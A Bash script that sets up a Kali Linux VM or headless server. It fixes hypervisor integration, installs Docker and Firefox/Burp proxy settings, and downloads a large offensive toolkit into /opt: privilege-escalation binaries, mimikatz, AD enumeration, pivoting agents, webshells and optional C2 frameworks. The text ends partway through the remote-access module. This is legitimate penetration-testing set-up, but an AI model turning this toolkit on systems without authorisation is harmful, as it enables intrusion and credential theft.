#!/usr/bin/env bash
# =============================================================================
#  kali-setup.sh  -  Set up a fresh Kali VM or Remote/Headless Kali Server
#
#  Modular + idempotent: every module can run on its own and can be re-run.
#
#  Usage:
#    sudo ./kali-setup.sh                     # default profile (vm)
#    sudo ./kali-setup.sh --profile server    # headless / remote Kali server
#    sudo ./kali-setup.sh --only vm,tools     # selected modules only
#    sudo ./kali-setup.sh --skip pimp         # everything except pimpmykali
#    sudo ./kali-setup.sh --list              # list profiles and modules
#
#  All settings live in the CONFIG block below. Edit them once, then run.
# =============================================================================
set -uo pipefail

# ============================================================================
#  CONFIG  -  edit these values
# ============================================================================

# Default profile when --profile is omitted: "vm", "server", or "all"
DEFAULT_PROFILE="vm"

# Git URL of your DoubleAgent repo (private repo: SSH URL, e.g. git@github.com:<user>/DoubleAgent.git)
DOUBLEAGENT_REPO=""

# GitHub token (optional): raises the GitHub API limit from 60 to 5000 requests/h
GITHUB_TOKEN=""

# Burp proxy listener (used for the FoxyProxy profile and the CA download)
BURP_HOST="127.0.0.1"
BURP_PORT="8080"

# Caido headless systemd service (autostart on boot): 1 = enabled, 0 = manual only
CAIDO_SERVICE=1
# Port for Caido CLI (8081 avoids clashing with Burp Suite on 8080)
CAIDO_PORT="8081"
# Bind address for Caido service:
#   "127.0.0.1" = localhost + SSH port-forwarding only (safest default)
#   "0.0.0.0"   = also reachable directly via Tailscale / VM NAT or router port-forwarding (guarded by UFW on server profile)
CAIDO_BIND="127.0.0.1"

# VirtualBox Guest Additions source: "apt" (Kali packages) or "iso" (inserted Guest Additions CD)
VBOX_MODE="apt"

# Install the C2 frameworks Sliver + Havoc: 1 = yes, 0 = no
INSTALL_C2=0

# --- Remote / Headless Server settings (used by docker, remote, firewall, tailscale) ---

# Install Exegol (isolated project containers via pipx, requires Docker): 1 = yes, 0 = no
INSTALL_EXEGOL=1

# KasmVNC release version (e.g. "1.5.0") or "latest" to auto-detect from GitHub releases
KASM_VER="1.5.0"

# Local network subnet for SSH fallback (prevents lockout even if Tailscale is down)
LAN_SUBNET="192.168.0.0/16"

# UFW mode: "zerotrust" (GUI only via Tailscale or SSH tunnel) or "minimal" (RDP/KasmVNC also open on LAN)
FIREWALL_MODE="zerotrust"

# Allow incoming connections on tun0 (HTB/THM/client OpenVPN reverse shells & HTTP servers): 1 = yes, 0 = no
UFW_ALLOW_TUN0=0

# Base folder for tools, and the log file
OPT=/opt
LOG=/var/log/kali-setup.log

# ============================================================================
#  END OF CONFIG
# ============================================================================

SCRIPT_VERSION="1.4.0"

VM_MODULES=(base vm pimp tools links guide doubleagent firefox extras)
SERVER_MODULES=(base pimp docker tools links guide doubleagent firefox remote firewall extras tailscale)
ALL_MODULES=(base vm pimp docker tools links guide doubleagent firefox remote firewall extras tailscale)

C_G=$'\e[32m'; C_Y=$'\e[33m'; C_R=$'\e[31m'; C_B=$'\e[34m'; C_D=$'\e[2m'; C_BOLD=$'\e[1m'; C_0=$'\e[0m'
info() { echo "${C_B}[*]${C_0} $*" | tee -a "$LOG"; }
ok()   { echo "${C_G}[+]${C_0} $*" | tee -a "$LOG"; }
warn() { echo "${C_Y}[!]${C_0} $*" | tee -a "$LOG"; }
err()  { echo "${C_R}[-]${C_0} $*" | tee -a "$LOG"; }
FAILED=()

run() {
  # run "<label>" <cmd...>: runs a command with output to the log and shows a live
  # spinner with elapsed time and the latest log line, so you can see it is working.
  local label=$1; shift
  local start=$SECONDS rc
  echo "[run] $label" >> "$LOG"
  if [[ ! -t 1 ]]; then
    "$@" >>"$LOG" 2>&1; rc=$?
  else
    "$@" >>"$LOG" 2>&1 &
    local pid=$! i=0 spin='|/-\' last cols width
    while kill -0 "$pid" 2>/dev/null; do
      cols=$(tput cols 2>/dev/null || echo 100)
      width=$(( cols - ${#label} - 16 )); (( width < 10 )) && width=10
      last=$(tail -n1 "$LOG" 2>/dev/null | tr -d '\r' | tr -cd '[:print:]')
      printf '\r\e[K%s %s %s %s' "${C_B}${spin:i++%4:1}${C_0}" "$label" "${C_D}[$((SECONDS - start))s]" "${last:0:$width}${C_0}"
      sleep 0.5
    done
    wait "$pid"; rc=$?
    printf '\r\e[K'
  fi
  if (( rc == 0 )); then ok "$label ${C_D}($((SECONDS - start))s)${C_0}"; fi
  return $rc
}

# The "real" (non-root) user, for home configs
REAL_USER="${SUDO_USER:-kali}"
REAL_HOME="$(getent passwd "$REAL_USER" | cut -d: -f6)"
[[ -z "$REAL_HOME" ]] && REAL_HOME="/home/$REAL_USER"
as_user() { sudo -u "$REAL_USER" -H "$@"; }

export DEBIAN_FRONTEND=noninteractive
APT_OPTS=(-y -o Dpkg::Options::=--force-confdef -o Dpkg::Options::=--force-confold -o Dpkg::Progress-Fancy=0)

apt_install() {
  # installs only what is missing and skips packages that do not exist
  local missing=() p
  for p in "$@"; do
    dpkg -s "$p" &>/dev/null && continue
    if apt-cache show "$p" &>/dev/null; then missing+=("$p"); else warn "Package not in repo: $p"; fi
  done
  ((${#missing[@]})) || return 0
  run "apt install (${#missing[@]}): ${missing[*]:0:6}$( ((${#missing[@]} > 6)) && echo ' ...')" \
      apt-get install "${APT_OPTS[@]}" "${missing[@]}" || { err "apt install failed: ${missing[*]}"; return 1; }
}

git_sync() {
  # git_sync <url> <dest>: clone or update
  local url=$1 dst=$2
  if [[ -d "$dst/.git" ]]; then
    run "git pull $(basename "$dst")" git -C "$dst" pull --ff-only -q || warn "pull failed: $dst"
  else
    run "git clone $(basename "$dst")" git clone -q --depth 1 "$url" "$dst" || { err "clone failed: $url"; return 1; }
  fi
}

gh_latest() {
  # gh_latest <owner/repo> <asset-regex> <dest-file>
  # downloads the matching asset of the latest release. Skips if the file exists (FORCE=1 overrides).
  local repo=$1 rx=$2 dst=$3 url auth=()
  [[ -s "$dst" && "${FORCE:-0}" != 1 ]] && return 0
  [[ -n "${GITHUB_TOKEN:-}" ]] && auth=(-H "Authorization: Bearer $GITHUB_TOKEN")
  url=$(curl -fsSL "${auth[@]}" "https://api.github.com/repos/$repo/releases/latest" \
        | jq -r --arg rx "$rx" '.assets[] | select(.name|test($rx)) | .browser_download_url' | head -n1)
  if [[ -z "$url" || "$url" == null ]]; then err "no asset /$rx/ in $repo"; return 1; fi
  mkdir -p "$(dirname "$dst")"
  echo -ne "${C_D}    downloading $(basename "$dst") ...${C_0}\r"
  curl -fsSL -o "$dst" "$url" && ok "downloaded: $(basename "$dst")  ($repo)" || { err "download failed: $url"; return 1; }
}

extract_into() {
  # extract_into <archive> <dest-dir>: unpacks tar.gz / zip / gz
  local a=$1 d=$2
  mkdir -p "$d"
  case "$a" in
    *.tar.gz|*.tgz) tar -xzf "$a" -C "$d" ;;
    *.zip)          unzip -oq "$a" -d "$d" ;;
    *.gz)           gunzip -c "$a" > "$d/$(basename "${a%.gz}")" ;;
  esac
}

pipx_install() {
  # pipx_install <name> [spec]   as the real user, so it ends up in ~/.local/bin
  local name=$1 spec=${2:-$1}
  as_user pipx list --short 2>/dev/null | grep -qi "^$name " && return 0
  run "pipx install $name" as_user pipx install "$spec" || { err "pipx failed: $spec"; return 1; }
}

append_once() {
  # append_once <file> <marker> <content>: appends a block only once
  local f=$1 m=$2 c=$3
  grep -qF "$m" "$f" 2>/dev/null && return 0
  printf '\n# >>> %s >>>\n%s\n# <<< %s <<<\n' "$m" "$c" "$m" >> "$f"
}

link_opt() {
  # link_opt <target> <link-name>: symlink in /opt, only if the target exists
  local t=$1 n=$2
  if [[ -e "$t" ]]; then
    ln -sfn "$t" "$OPT/$n" && ok "/opt/$n -> $t"
  else
    warn "skipped /opt/$n (missing: $t)"
  fi
}

# ================================================================== MODULES

# ---------------------------------------------------------------- base
mod_base() {
  info "== base: update + core packages =="
  run "apt update" apt-get update
  info "Full upgrade can take 10-30 minutes on a fresh VM. The line below shows live progress."
  run "apt full-upgrade" apt-get full-upgrade "${APT_OPTS[@]}" || warn "full-upgrade had errors, see $LOG"
  apt_install git curl wget jq unzip p7zip-full build-essential dkms "linux-headers-$(uname -r)" \
              ca-certificates gnupg lsb-release apt-transport-https \
              pipx python3-venv golang-go tmux rlwrap xclip ntpsec-ntpdate chrony \
              seclists wordlists
  as_user pipx ensurepath >>"$LOG" 2>&1
  # unpack rockyou
  [[ -f /usr/share/wordlists/rockyou.txt.gz && ! -f /usr/share/wordlists/rockyou.txt ]] && \
    gunzip -k /usr/share/wordlists/rockyou.txt.gz && ok "rockyou.txt unpacked"
  run "apt autoremove" apt-get autoremove -y
}

# ---------------------------------------------------------------- vm
mod_vm() {
  info "== vm: guest integration =="
  local virt; virt=$(systemd-detect-virt 2>/dev/null || echo none)
  info "Detected hypervisor: $virt"
  case "$virt" in
    vmware) vm_vmware ;;
    oracle) vm_vbox ;;
    kvm|qemu) apt_install spice-vdagent qemu-guest-agent && ok "KVM/QEMU guest tools installed" ;;
    none) warn "No VM detected, module skipped" ;;
    *) warn "Unknown hypervisor '$virt', nothing done" ;;
  esac
}

vm_vmware() {
  # remove VirtualBox leftovers that clash with VMware
  dpkg -l | grep -q 'virtualbox-guest' && apt-get purge -y 'virtualbox-guest-*' >>"$LOG" 2>&1
  apt_install open-vm-tools open-vm-tools-desktop fuse3
  systemctl enable --now open-vm-tools >>"$LOG" 2>&1 || true

  # FIX 1: invisible mouse pointer.
  # Cause: vmwgfx hardware cursor under modesetting (kernel 6.16 to 6.17.11, and
  # VMware Workstation 25.x). Forcing a software cursor is the most robust workaround.
  mkdir -p /etc/X11/xorg.conf.d
  cat > /etc/X11/xorg.conf.d/20-swcursor.conf <<'EOF'
# kali-setup: software cursor against invisible mouse pointer in VMware
Section "Device"
    Identifier "Configured Video Device"
    Driver     "modesetting"
    Option     "SWcursor" "true"
EndSection
EOF
  ok "SWcursor fix written (/etc/X11/xorg.conf.d/20-swcursor.conf)"

  # FIX 2: complete cursor and icon themes (missing icons)
  apt_install adwaita-icon-theme hicolor-icon-theme kali-themes xcursor-themes dmz-cursor-theme
  local d; for d in /usr/share/icons/*/; do
    [[ -f "$d/index.theme" ]] && gtk-update-icon-cache -f -q "$d" 2>/dev/null
  done
  as_user mkdir -p "$REAL_HOME/.icons/default"
  cat > "$REAL_HOME/.icons/default/index.theme" <<'EOF'
[Icon Theme]
Inherits=Adwaita
EOF
  chown -R "$REAL_USER:" "$REAL_HOME/.icons"
  # Xfce: set cursor theme/size explicitly (if an Xfce session is running)
  if command -v xfconf-query &>/dev/null && pgrep -u "$REAL_USER" xfce4-session &>/dev/null; then
    local bus; bus="unix:path=/run/user/$(id -u "$REAL_USER")/bus"
    as_user env DBUS_SESSION_BUS_ADDRESS="$bus" xfconf-query -c xsettings -p /Gtk/CursorThemeName -n -t string -s Adwaita 2>/dev/null
    as_user env DBUS_SESSION_BUS_ADDRESS="$bus" xfconf-query -c xsettings -p /Gtk/CursorThemeSize -n -t int -s 24 2>/dev/null
  fi
  ok "Icon caches rebuilt, cursor theme set"

  # FIX 3: resolution stuck (Kali bug 9496): xrandr --auto on login
  mkdir -p /etc/xdg/autostart
  cat > /etc/xdg/autostart/kali-setup-xrandr.desktop <<'EOF'
[Desktop Entry]
Type=Application
Name=VM display autofit
Exec=sh -c "sleep 3; xrandr --auto"
NoDisplay=true
EOF
  ok "xrandr autostart created"

  warn "Check the VMware host side: VM Settings > Display > try turning '3D acceleration' OFF if icons/cursor still misbehave."
  warn "Check the kernel: $(uname -r). The vmwgfx cursor fix is upstream since 6.17.12. 'apt full-upgrade' + reboot often fixes it already."
}

vm_vbox() {
  dpkg -l | grep -q 'open-vm-tools' && apt-get purge -y open-vm-tools open-vm-tools-desktop >>"$LOG" 2>&1
  apt_install build-essential dkms "linux-headers-$(uname -r)"

  if [[ "$VBOX_MODE" == iso ]]; then
    # Additions from the inserted CD (Devices > Insert Guest Additions CD image)
    # Remove the Kali packages first, otherwise two versions collide = typical reason for "doesn't work"
    apt-get purge -y 'virtualbox-guest-*' >>"$LOG" 2>&1
    mkdir -p /media/vboxga
    mountpoint -q /media/vboxga || mount -o ro /dev/cdrom /media/vboxga 2>>"$LOG" || { err "No Guest Additions CD inserted"; return 1; }
    run "VBoxLinuxAdditions.run (builds kernel modules)" sh /media/vboxga/VBoxLinuxAdditions.run --nox11
    umount /media/vboxga
    ok "Guest Additions installed from ISO (version must match the host VirtualBox)"
  else
    # Kali repo packages. If the ISO variant was installed before: remove it.
    local u; for u in /opt/VBoxGuestAdditions-*/uninstall.sh; do
      [[ -x "$u" ]] && { warn "Removing ISO Additions ($u), a mixed install breaks clipboard/resize"; "$u" >>"$LOG" 2>&1; }
    done
    apt_install virtualbox-guest-x11 virtualbox-guest-utils
  fi

  systemctl enable --now virtualbox-guest-utils.service >>"$LOG" 2>&1 || systemctl enable --now vboxadd-service >>"$LOG" 2>&1 || true
  usermod -aG vboxsf "$REAL_USER" 2>/dev/null && ok "$REAL_USER added to group vboxsf (shared folders)"

  # make sure the VBoxClient services (clipboard, DnD, resize) start on login
  mkdir -p /etc/xdg/autostart
  cat > /etc/xdg/autostart/kali-setup-vboxclient.desktop <<'EOF'
[Desktop Entry]
Type=Application
Name=VBoxClient all
Exec=sh -c "VBoxClient --clipboard; VBoxClient --draganddrop; VBoxClient --vmsvga; VBoxClient --seamless"
NoDisplay=true
EOF
  ok "VBoxClient autostart created"

  warn "VirtualBox host side (VM powered off):"
  warn "  Display > Graphics Controller: VMSVGA, 128 MB VRAM. On cursor/resize bugs: try VBoxSVGA."
  warn "  General > Advanced > Shared Clipboard + Drag'n'Drop: bidirectional"
  warn "  The Extension Pack MUST have exactly the same version as VirtualBox itself (File > Tools > Extensions)."
  warn "  If VirtualBox came from a distro repo: prefer the Oracle build + matching Extension Pack."
}

# ---------------------------------------------------------------- pimp
mod_pimp() {
  info "== pimp: pimpmykali =="
  git_sync https://github.com/Dewalt-arch/pimpmykali "$OPT/pimpmykali" || return 1
  chmod +x "$OPT/pimpmykali/pimpmykali.sh"
  # --autonoroot: no menu, no prompts, does not enable root login
  ( cd "$OPT/pimpmykali" && ./pimpmykali.sh --autonoroot ) 2>&1 | tee -a "$LOG"
  ok "pimpmykali done"
}

# ---------------------------------------------------------------- docker
mod_docker() {
  info "== docker: official Docker CE + Compose v2 + Exegol =="
  if dpkg -s docker-ce docker-compose-plugin &>/dev/null; then
    ok "Docker CE + Compose plugin already installed"
  else
    # Remove conflicting distro/pimpmykali packages first (docker.io vs docker-ce)
    local old=() p
    for p in docker docker-engine docker.io containerd runc; do
      dpkg -s "$p" &>/dev/null && old+=("$p")
    done
    if ((${#old[@]})); then
      run "remove conflicting docker pkgs (${old[*]})" apt-get remove -y "${old[@]}" || warn "Could not remove all old docker packages"
    fi

    apt_install ca-certificates curl gnupg lsb-release apt-transport-https
    install -m 0755 -d /etc/apt/keyrings
    if run "fetch Docker GPG key" bash -c 'curl -fsSL https://download.docker.com/linux/debian/gpg | gpg --dearmor --yes -o /etc/apt/keyrings/docker.gpg'; then
      chmod a+r /etc/apt/keyrings/docker.gpg
    else
      err "Failed to fetch Docker GPG key"; return 1
    fi

    # Kali has no dedicated Docker repo; pin Debian bookworm stable
    echo "deb [arch=$(dpkg --print-architecture) signed-by=/etc/apt/keyrings/docker.gpg] https://download.docker.com/linux/debian bookworm stable" \
      > /etc/apt/sources.list.d/docker.list
    run "apt update (Docker CE repo)" apt-get update
    apt_install docker-ce docker-ce-cli containerd.io docker-buildx-plugin docker-compose-plugin || return 1
  fi

  usermod -aG docker "$REAL_USER" && ok "$REAL_USER added to group docker (re-login or run 'newgrp docker')"
  systemctl enable --now docker >>"$LOG" 2>&1 && ok "docker service enabled and started"

  if [[ "$INSTALL_EXEGOL" == 1 ]]; then
    apt_install pipx
    as_user pipx ensurepath >>"$LOG" 2>&1
    pipx_install exegol
  fi

  warn "Note: Docker bypasses UFW for 0.0.0.0 port bindings. Bind container ports to 127.0.0.1 (-p 127.0.0.1:PORT:PORT)."
  warn "Note: Do not re-run pimpmykali's Docker fix (docker.io) after installing Docker CE."
}

# ---------------------------------------------------------------- tools
mod_tools() {
  info "== tools: /opt toolkit =="
  apt_install peass netexec bloodhound bloodhound-ce-python neo4j bloodyad certipy-ad evil-winrm \
              impacket-scripts responder mitm6 ligolo-ng chisel feroxbuster ffuf gobuster \
              enum4linux-ng kerbrute penelope mimikatz powersploit windows-binaries \
              nishang ldapdomaindump smbmap coercer pspy sqlmap hashcat john hydra \
              nmap masscan nikto caido-cli caido

  local W=$OPT/privesc/windows L=$OPT/privesc/linux P=$OPT/pivot A=$OPT/ad X=$OPT/transfer
  mkdir -p "$W" "$L" "$P" "$A" "$X" "$OPT/web" "$OPT/wordlists"

  # --- PEAS (always fresh, releases change often)
  FORCE=1 gh_latest peass-ng/PEASS-ng '^linpeas\.sh$'       "$L/linpeas.sh"
  FORCE=1 gh_latest peass-ng/PEASS-ng '^winPEASx64\.exe$'   "$W/winPEASx64.exe"
  FORCE=1 gh_latest peass-ng/PEASS-ng '^winPEASany\.exe$'   "$W/winPEASany.exe"
  FORCE=1 gh_latest peass-ng/PEASS-ng '^winPEAS\.bat$'      "$W/winPEAS.bat"
  ln -sfn "$L/linpeas.sh" "$OPT/linpeas.sh"

  # --- Linux privesc
  gh_latest DominicBreuker/pspy '^pspy64$' "$L/pspy64"
  gh_latest DominicBreuker/pspy '^pspy32$' "$L/pspy32"
  [[ -s "$L/les.sh" ]] || curl -fsSL -o "$L/les.sh" https://raw.githubusercontent.com/The-Z-Labs/linux-exploit-suggester/master/linux-exploit-suggester.sh
  git_sync https://github.com/diego-treitos/linux-smart-enumeration "$L/lse"

  # --- Windows privesc
  gh_latest itm4n/PrintSpoofer '^PrintSpoofer64\.exe$' "$W/PrintSpoofer64.exe"
  gh_latest itm4n/PrintSpoofer '^PrintSpoofer32\.exe$' "$W/PrintSpoofer32.exe"
  gh_latest BeichenDream/GodPotato '^GodPotato-NET4\.exe$' "$W/GodPotato-NET4.exe"
  gh_latest BeichenDream/GodPotato '^GodPotato-NET35\.exe$' "$W/GodPotato-NET35.exe"
  gh_latest antonioCoco/JuicyPotatoNG 'JuicyPotatoNG\.zip$' /tmp/jpng.zip && extract_into /tmp/jpng.zip "$W"
  gh_latest antonioCoco/RunasCs 'RunasCs\.zip$' /tmp/runascs.zip && extract_into /tmp/runascs.zip "$W"
  # Rubeus, Seatbelt, SharpUp, Certify and more (precompiled)
  git_sync https://github.com/r3motecontrol/Ghostpack-CompiledBinaries "$W/Ghostpack"
  # SharpHound (matching BloodHound CE)
  gh_latest SpecterOps/SharpHound '^SharpHound_v[0-9.]+(_windows_x86)?\.zip$' /tmp/sharphound.zip && extract_into /tmp/sharphound.zip "$A/SharpHound"
  ln -sfn /usr/share/windows-resources/mimikatz "$W/mimikatz" 2>/dev/null
  ln -sfn /usr/share/windows-resources/binaries/nc.exe "$W/nc.exe" 2>/dev/null
  ln -sfn /usr/share/windows-resources/powersploit "$W/PowerSploit" 2>/dev/null
  ln -sfn /usr/share/nishang "$W/nishang" 2>/dev/null

  # --- Pivoting (agents for the target, proxy comes from apt)
  gh_latest nicocha30/ligolo-ng 'agent_.*_linux_amd64\.tar\.gz$'  /tmp/lg-agent-lin.tgz && extract_into /tmp/lg-agent-lin.tgz "$P/ligolo-agent-linux"
  gh_latest nicocha30/ligolo-ng 'agent_.*_windows_amd64\.zip$'    /tmp/lg-agent-win.zip && extract_into /tmp/lg-agent-win.zip "$P/ligolo-agent-windows"
  gh_latest jpillora/chisel '_linux_amd64\.gz$'   /tmp/chisel-lin.gz && gunzip -c /tmp/chisel-lin.gz > "$P/chisel_linux_amd64"
  gh_latest jpillora/chisel '_windows_amd64\.gz$' /tmp/chisel-win.gz && gunzip -c /tmp/chisel-win.gz > "$P/chisel_windows_amd64.exe"

  # --- AD
  gh_latest ropnop/kerbrute 'kerbrute_linux_amd64$' "$A/kerbrute" # fallback in case the apt package is missing
  git_sync https://github.com/urbanadventurer/username-anarchy "$A/username-anarchy"
  command -v coercer &>/dev/null || pipx_install coercer
  command -v bloodyAD &>/dev/null || pipx_install bloodyAD
  command -v certipy-ad &>/dev/null || command -v certipy &>/dev/null || pipx_install certipy-ad

  # --- Web
  git_sync https://github.com/ticarpi/jwt_tool "$OPT/web/jwt_tool"
  [[ -d "$OPT/web/jwt_tool/.venv" ]] || { python3 -m venv "$OPT/web/jwt_tool/.venv" && run "pip deps jwt_tool" "$OPT/web/jwt_tool/.venv/bin/pip" install -q -r "$OPT/web/jwt_tool/requirements.txt"; }
  cat > /usr/local/bin/jwt_tool <<EOF
#!/bin/sh
exec $OPT/web/jwt_tool/.venv/bin/python $OPT/web/jwt_tool/jwt_tool.py "\$@"
EOF
  chmod +x /usr/local/bin/jwt_tool

  # --- Transfer
  pipx_install uploadserver

  # --- Wordlists: convenient paths
  ln -sfn /usr/share/seclists "$OPT/wordlists/seclists"
  ln -sfn /usr/share/wordlists/rockyou.txt "$OPT/wordlists/rockyou.txt"

  # --- Optional C2s from the guide (06.6)
  if [[ "$INSTALL_C2" == 1 ]]; then apt_install sliver havoc; fi

  # --- Caido headless systemd service (autostart)
  if [[ "$CAIDO_SERVICE" == 1 ]]; then
    local caido_bin
    caido_bin=$(command -v caido-cli 2>/dev/null || true)
    if [[ -n "$caido_bin" ]]; then
      cat > /etc/systemd/system/caido.service <<EOF
[Unit]
Description=Caido CLI Headless Server
After=network-online.target
Wants=network-online.target

[Service]
Type=simple
User=$REAL_USER
Group=$REAL_USER
WorkingDirectory=$REAL_HOME
Environment=HOME=$REAL_HOME
ExecStart=$caido_bin --listen ${CAIDO_BIND}:${CAIDO_PORT} --no-open
Restart=on-failure
RestartSec=5

[Install]
WantedBy=multi-user.target
EOF
      systemctl daemon-reload >>"$LOG" 2>&1
      systemctl enable caido.service >>"$LOG" 2>&1
      systemctl restart caido.service >>"$LOG" 2>&1 \
        && ok "Caido service enabled and running on http://${CAIDO_BIND}:${CAIDO_PORT}" \
        || warn "Caido service created but failed to start (check: journalctl -u caido)"
    else
      warn "caido-cli not found; skipping caido.service"
    fi
  fi

  chmod -R a+rX "$OPT"
  chmod +x "$L"/* "$P"/chisel_* "$A/kerbrute" 2>/dev/null
  rm -f /tmp/jpng.zip /tmp/runascs.zip /tmp/sharphound.zip /tmp/lg-agent-* /tmp/chisel-*
  ok "Toolkit is in $OPT/{privesc,pivot,ad,web,transfer,wordlists}"
}

# ---------------------------------------------------------------- links
mod_links() {
  info "== links: shortcuts in /opt to frequently used folders =="
  # make sure the packages that own these folders are there
  apt_install webshells laudanum exploitdb windows-binaries peass

  # Shells / payloads
  link_opt /usr/share/webshells                          webshells
  link_opt /usr/share/laudanum                           laudanum
  link_opt /usr/share/nishang                            nishang
  link_opt /usr/share/windows-resources                  windows-resources
  link_opt /usr/share/windows-resources/binaries         windows-binaries
  link_opt /usr/share/windows-resources/mimikatz         mimikatz
  link_opt /usr/share/windows-resources/powersploit      powersploit
  link_opt /usr/share/peass                              peass
  # Wordlists / rules
  link_opt /usr/share/wordlists                          wordlists-kali
  link_opt /usr/share/seclists                           SecLists
  link_opt /usr/share/hashcat/rules                      hashcat-rules
  link_opt /usr/share/john                               john
  # Exploits / scripts
  link_opt /usr/share/exploitdb                          exploitdb
  link_opt /usr/share/nmap/scripts                       nmap-scripts
  link_opt /usr/share/metasploit-framework/modules       msf-modules
  link_opt /usr/share/responder                          responder
}

# ---------------------------------------------------------------- guide
mod_guide() {
  info "== guide: tools from Reference Guide V4 that Kali does not ship by default =="
  # Recon / OSINT (01.x)
  apt_install amass subfinder naabu dnsx httpx-toolkit nuclei gowitness whatweb wafw00f
  # Web (03.x): upload, SSTI, GraphQL, prototype pollution, WordPress, BeEF
  apt_install wpscan beef-xss commix katana
  local r; for r in vladko312/SSTImap dolevf/graphw00f; do
    local d="$OPT/web/${r#*/}"
    git_sync "https://github.com/$r" "$d" || continue
    [[ -d "$d/.venv" ]] || { python3 -m venv "$d/.venv" && run "pip deps ${r#*/}" "$d/.venv/bin/pip" install -q -r "$d/requirements.txt"; }
  done
  # Databases (04.x)
  apt_install mongodb-clients sqlite3 odat
  # AD / relay (05.x, 12.7)
  apt_install krb5-user python3-ldap3
  pipx_install pywhisker "git+https://github.com/ShutdownRepo/pywhisker"
  pipx_install pre2k "git+https://github.com/garrettfoster13/pre2k"
  git_sync https://github.com/Greenwolf/ntlm_theft "$OPT/ad/ntlm_theft"
  # Pivoting (09.x)
  apt_install proxychains4 sshuttle
  # Shells & files (13.x, 14.x)
  apt_install steghide stegseek exiftool binwalk
  # Cracking (15.x)
  apt_install cewl crunch hashid name-that-hash
  # Cloud (10.x)
  apt_install awscli
  pipx_install pacu
  # Containers / K8s (21.x)
  apt_install kubectl
  gh_latest cdk-team/CDK 'cdk_linux_amd64$' "$OPT/privesc/linux/cdk"
  # IoT / firmware (19.x)
  apt_install minicom picocom
  ok "Guide extras installed"
}

# ---------------------------------------------------------------- doubleagent
mod_doubleagent() {
  info "== doubleagent =="
  if [[ -z "$DOUBLEAGENT_REPO" ]]; then
    warn "DOUBLEAGENT_REPO is empty. Set it in the CONFIG block at the top of $0, then run: sudo $0 --only doubleagent"
    return 0
  fi
  local dst=$OPT/DoubleAgent
  # clone as the real user so the user's SSH keys/credentials are used
  if [[ -d "$dst/.git" ]]; then
    as_user git -C "$dst" pull --ff-only -q && ok "DoubleAgent updated"
  else
    mkdir -p "$dst" && chown "$REAL_USER:" "$dst"
    as_user git clone -q "$DOUBLEAGENT_REPO" "$dst" || { err "DoubleAgent clone failed"; return 1; }
    ok "DoubleAgent cloned"
  fi

  local installer="$dst/scripts/install-linux.sh"
  if [[ ! -f "$installer" ]]; then
    err "Installer not found: $installer"
    return 1
  fi
  chmod +x "$installer"
  info "Running scripts/install-linux.sh"
  # runs as root, SUDO_USER stays set so the installer knows the real user
  ( cd "$dst" && SUDO_USER="$REAL_USER" bash scripts/install-linux.sh ) 2>&1 | tee -a "$LOG"
  if [[ ${PIPESTATUS[0]} -eq 0 ]]; then ok "DoubleAgent installed ($dst)"; else err "install-linux.sh failed, see $LOG"; return 1; fi
}

# ---------------------------------------------------------------- firefox
mod_firefox() {
  info "== firefox: FoxyProxy + Burp CA via enterprise policy =="
  local certdir=/usr/local/share/kali-setup
  mkdir -p "$certdir"

  # fetch the Burp CA if Burp is running (the proxy listener serves it at /cert as DER)
  if curl -fs --max-time 3 -o "$certdir/burp-ca.der" "http://$BURP_HOST:$BURP_PORT/cert"; then
    ok "Burp CA fetched from http://$BURP_HOST:$BURP_PORT/cert"
  elif [[ -s "$certdir/burp-ca.der" ]]; then
    ok "Burp CA already present"
  else
    warn "Burp is not running. Start Burp, then run 'sudo burp-cert' (helper is created below)."
  fi

  local policy
  policy=$(cat <<EOF
{
  "policies": {
    "DisableTelemetry": true,
    "DisableFirefoxStudies": true,
    "DontCheckDefaultBrowser": true,
    "OverrideFirstRunPage": "",
    "Certificates": {
      "ImportEnterpriseRoots": true,
      "Install": ["$certdir/burp-ca.der"]
    },
    "ExtensionSettings": {
      "foxyproxy@eric.h.jung": {
        "installation_mode": "force_installed",
        "install_url": "https://addons.mozilla.org/firefox/downloads/latest/foxyproxy-standard/latest.xpi"
      },
      "wappalyzer@crunchlabz.com": {
        "installation_mode": "normal_installed",
        "install_url": "https://addons.mozilla.org/firefox/downloads/latest/wappalyzer/latest.xpi"
      },
      "{9350bc42-47fb-4598-ae0f-825e3dd9ceba}": {
        "installation_mode": "normal_installed",
        "install_url": "https://addons.mozilla.org/firefox/downloads/latest/cookie-editor/latest.xpi"
      }
    },
    "Preferences": {
      "network.proxy.allow_hijacking_localhost": { "Value": true, "Status": "default" },
      "browser.aboutConfig.showWarning": { "Value": false, "Status": "default" }
    },
    "3rdparty": {
      "Extensions": {
        "foxyproxy@eric.h.jung": {
          "data": [
            { "active": true, "title": "Burp", "type": "http", "hostname": "$BURP_HOST", "port": "$BURP_PORT", "color": "#ff6633" }
          ]
        }
      }
    }
  }
}
EOF
)
  # Kali firefox-esr reads these locations; /etc survives package updates
  local d
  for d in /etc/firefox/policies /etc/firefox-esr/policies /usr/lib/firefox-esr/distribution; do
    mkdir -p "$d" && echo "$policy" > "$d/policies.json"
  done
  ok "policies.json written (restart Firefox, check with about:policies)"

  # FoxyProxy import file as a safe fallback (Options > Import)
  cat > "$REAL_HOME/foxyproxy-burp.json" <<EOF
{
  "mode": "disable",
  "data": [
    { "active": true, "title": "Burp", "type": "http", "hostname": "$BURP_HOST", "port": "$BURP_PORT",
      "username": "", "password": "", "cc": "", "city": "", "color": "#ff6633", "pac": "", "pacString": "",
      "proxyDNS": true, "include": [], "exclude": [], "tabProxy": [] }
  ]
}
EOF
  chown "$REAL_USER:" "$REAL_HOME/foxyproxy-burp.json"

  # helper: fetch the Burp CA later
  cat > /usr/local/bin/burp-cert <<EOF
#!/bin/sh
# fetches the Burp CA from a running Burp and installs it for the Firefox policy + system store
set -e
curl -fsS --max-time 5 -o $certdir/burp-ca.der http://$BURP_HOST:$BURP_PORT/cert
openssl x509 -inform DER -in $certdir/burp-ca.der -out /usr/local/share/ca-certificates/burp-ca.crt
update-ca-certificates >/dev/null
echo "[+] Burp CA installed. Restart Firefox."
EOF
  chmod +x /usr/local/bin/burp-cert
  [[ -s "$certdir/burp-ca.der" ]] && /usr/local/bin/burp-cert >>"$LOG" 2>&1
  ok "FoxyProxy fallback: ~/foxyproxy-burp.json  |  helper: sudo burp-cert"
}

# ---------------------------------------------------------------- remote
mod_remote() {
  info "== remote: SSH + XRDP + KasmVNC (headless remote desktop) =="
  apt_install openssh-server xrdp xorgxrdp dbus-x11

  # XRDP session for Windows Remote Desktop (mstsc.exe)
  printf 'xfce4-session\n' > "$REAL_HOME/.xsession"
  chmod +x "$REAL_HOME/.xsession"
